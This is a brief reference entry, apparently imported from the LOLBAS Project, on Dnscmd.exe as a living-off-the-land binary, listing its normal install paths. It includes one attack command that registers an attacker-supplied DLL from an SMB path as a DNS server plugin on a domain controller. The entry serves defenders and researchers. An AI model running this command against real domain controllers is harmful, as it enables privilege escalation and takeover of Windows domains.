---
title: "Dnscmd.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Dnscmd.exe

A command-line interface for managing DNS servers

## How attackers use it
- **Execute** (T1543.003): Adds a specially crafted DLL as a plug-in of the DNS Service. This command must be run on a DC by a user that is at least a member of the DnsAdmins group. See the reference links for DLL details.
  `dnscmd.exe dc1.lab.int /config /serverlevelplugindll {PATH_SMB:.dll}`

## Normal locations
- `C:\Windows\System32\Dnscmd.exe`
- `C:\Windows\SysWOW64\Dnscmd.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
